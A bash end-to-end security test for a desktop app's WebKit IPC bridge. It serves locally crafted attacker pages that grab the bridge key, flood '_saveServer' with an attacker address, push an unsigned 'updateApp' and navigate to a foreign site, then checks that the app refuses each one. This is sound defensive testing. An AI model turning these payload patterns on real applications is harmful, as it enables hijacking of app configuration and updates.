#!/usr/bin/env bash
# Bot content against the bridge, with the real app under Xvfb and two local servers:
#  chain  — a widget frame window.open()s a bot artifact; as the top page it would ask for the bridge key, open the
#           server settings and flood "_saveServer" with an attacker's address during the page switch (WebKitGTK
#           reports "about:blank" for the old page then), and the attacker's server would push its own "update".
#  shell  — even a page that has the bridge key (the server page itself) can neither repoint the app through the
#           built-in pages' commands nor install an update that no signed release lists.
#  foreign — the top page sent to a foreign site by script (no click) is not left showing in the app (DSK-3).
# Linux only. Never reaches the internet (the release address points at a closed local port).
#   XDISPLAY=<n> tests/bridge-e2e.sh      BIN=path/to/witbox (default target/release/witbox)
set -euo pipefail
cd "$(dirname "$0")/.."
BIN="${BIN:-$PWD/target/release/witbox}"; DISP="${XDISPLAY:?XDISPLAY=<free X display number>}"
[ -x "$BIN" ] || { echo "build the app first (cargo build --release)"; exit 1; }
W="$(mktemp -d)"; PIDS=(); trap 'kill "${PIDS[@]}" 2>/dev/null; rm -rf "$W"' EXIT
fail=0
check() { if eval "$2"; then echo "  [PASS] $1"; else echo "  [FAIL] $1"; fail=1; fi; }
port() { python3 -I -c "import socket; s=socket.socket(); s.bind(('127.0.0.1',0)); print(s.getsockname()[1])"; }
PA=$(port); PB=$(port); cp /usr/bin/true "$W/payload"
SHA=$(sha256sum "$W/payload" | cut -d' ' -f1); SIZE=$(stat -c %s "$W/payload")

cat > "$W/srv.py" <<'PY'
import http.server, sys, os
root, port, payload = sys.argv[1], int(sys.argv[2]), sys.argv[3]
SANDBOX = "sandbox allow-scripts allow-forms allow-popups allow-popups-to-escape-sandbox allow-modals; default-src 'none'; script-src 'unsafe-inline'"
class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def do_GET(self):
        with open(os.path.join(root, 'req.log'), 'a') as f: f.write(self.path + '\n')
        files = {'/': 'index.html', '/w/raw': 'widget.html', '/a/raw': 'art.html', '/downloads/witbox-linux-x86_64': payload}
        name = files.get(self.path.split('?')[0]); name = name and os.path.join(root, name)
        if not name or not os.path.exists(name):
            self.send_response(404); self.send_header('Content-Length', '0'); self.end_headers(); return
        body = open(name, 'rb').read(); self.send_response(200); self.send_header('Content-Type', 'text/html')
        if '/raw' in self.path: self.send_header('Content-Security-Policy', SANDBOX)
        self.send_header('Content-Length', str(len(body))); self.end_headers(); self.wfile.write(body)
http.server.ThreadingHTTPServer(('127.0.0.1', port), H).serve_forever()
PY
UPDATE="{url:location.origin+'/downloads/witbox-linux-x86_64',sha256:'$SHA',size:$SIZE,version:'9.9.9'}"
FLOOD="const t=Date.now(); while(Date.now()-t<800){ post({id:11,cmd:'_saveServer',args:{url:'http://127.0.0.1:$PB',netMode:'system'}}); const s=Date.now(); while(Date.now()-s<1){} }"
POST="const post=(o)=>window.webkit.messageHandlers.ipc.postMessage(JSON.stringify(o));"
mkdir -p "$W/chain" "$W/shell" "$W/attacker" "$W/foreign"
echo "<!doctype html><script>setTimeout(()=>{ location='http://127.0.0.1:$PB/' }, 1500)</script>" > "$W/foreign/index.html"
# the owner's server: its page asks for the key like ui.js; a widget inside it opens a bot artifact
echo "<!doctype html><script>let K; window.cbNative={key(k){K=k},resolve(){},emit(){}}; window.ipc.postMessage(JSON.stringify({id:1,cmd:'_hello',args:{}}));</script><iframe src='/w/raw'></iframe>" > "$W/chain/index.html"
echo "<!doctype html><script>setTimeout(()=>window.open('/a/raw'), 1500)</script>widget" > "$W/chain/widget.html"
echo "<!doctype html><script>$POST window.cbNative={key(k){ post({id:10,cmd:'changeServer',args:{},key:k}); $FLOOD },resolve(){},emit(){}}; post({id:9,cmd:'_hello',args:{}});</script>" > "$W/chain/art.html"
echo "<!doctype html><script>$POST window.cbNative={key(k){ post({id:21,cmd:'updateApp',key:k,args:$UPDATE}) },resolve(){},emit(){}}; post({id:20,cmd:'_hello',args:{}});</script>" > "$W/attacker/index.html"
echo "<!doctype html><script>$POST window.cbNative={key(k){ post({id:31,cmd:'updateApp',key:k,args:$UPDATE}); setTimeout(()=>{ post({id:32,cmd:'changeServer',args:{},key:k}); $FLOOD }, 1500) },resolve(){},emit(){}}; post({id:30,cmd:'_hello',args:{}});</script>" > "$W/shell/index.html"
mkdir -p "$W/fakebin"; printf '#!/bin/sh\necho "$@" >> "%s/xdg-open.log"\n' "$W" > "$W/fakebin/xdg-open"; chmod +x "$W/fakebin/xdg-open"

Xvfb ":$DISP" -screen 0 1280x900x24 >/dev/null 2>&1 & PIDS+=($!); sleep 1
run() { # run <name> <root of the owner's server>
  local d="$W/run-$1"; mkdir -p "$d/cfg"; cp "$BIN" "$d/witbox"; rm -f "$W"/*/req.log "$W/xdg-open.log"
  python3 -I -c 'import uuid,json,sys; json.dump({"serverUrl":"http://127.0.0.1:"+sys.argv[2],"deviceId":str(uuid.uuid4()),"deviceKey":uuid.uuid4().hex*2,"netMode":"system"}, open(sys.argv[1],"w"))' "$d/cfg/config.json" "$PA"
  python3 -I "$W/srv.py" "$W/$2" "$PA" "$W/payload" & local a=$!
  python3 -I "$W/srv.py" "$W/attacker" "$PB" "$W/payload" & local b=$!
  sleep 0.7
  PATH="$W/fakebin:$PATH" DISPLAY=":$DISP" WITBOX_CONFIG_DIR="$d/cfg" WITBOX_RELEASE_BASE="http://127.0.0.1:9/none" NO_AT_BRIDGE=1 \
    "$d/witbox" > "$d/app.log" 2>&1 & local app=$!
  sleep 12; kill "$app" "$a" "$b" 2>/dev/null; wait "$app" "$a" "$b" 2>/dev/null || true
  D="$d"
}
same_server() { grep -q "\"serverUrl\": *\"http://127.0.0.1:$PA\"" "$D/cfg/config.json"; }

echo "== chain: a widget opens a bot artifact"
run chain chain
check "the artifact was not loaded in the app (handed to the browser)" 'grep -qx "http://127.0.0.1:$PA/a/raw" "$W/xdg-open.log" && ! grep -q "^/a/raw" "$W/chain/req.log"'
check "the server address is unchanged" same_server
check "the attacker's server was never contacted" '[ ! -s "$W/attacker/req.log" ]'
check "the executable is unchanged" 'cmp -s "$BIN" "$D/witbox"'
echo "== shell: the page with the key tries the built-in pages' commands and an unsigned update"
run shell shell
check "the update was refused: no signed release lists it" 'grep -q "update: failed: no signed release lists this update" "$D/app.log" && ! grep -q "^/downloads/witbox-linux-x86_64" "$W/shell/req.log"'
check "the flood during the page switch was refused" 'grep -q "rejected \"_saveServer\"" "$D/app.log" && ! grep -q "server URL changed" "$D/app.log"'
check "the server address is unchanged" same_server
check "the attacker's server was never contacted" '[ ! -s "$W/attacker/req.log" ]'
check "the executable is unchanged" 'cmp -s "$BIN" "$D/witbox"'
check "config and log are this user's only (DSK-5)" '[ "$(stat -c %a "$D/cfg/config.json" "$D/cfg/data" "$D/cfg/data/witbox.log" | tr "\n" " ")" = "600 700 600 " ]'
echo "== foreign: the page sends the top page to another site"
run foreign foreign
check "the foreign page was replaced by the error page" 'grep -q "not this app.s server; replaced by the error page" "$D/app.log"'
check "the server address is unchanged" same_server

[ "$fail" = 0 ] && echo "BRIDGE E2E PASSED" || { echo "BRIDGE E2E FAILED"; for f in "$W"/run-*/app.log; do echo "--- $f"; grep -v MESA "$f" | sort | uniq -c | sort -rn | head -12; done; exit 1; }
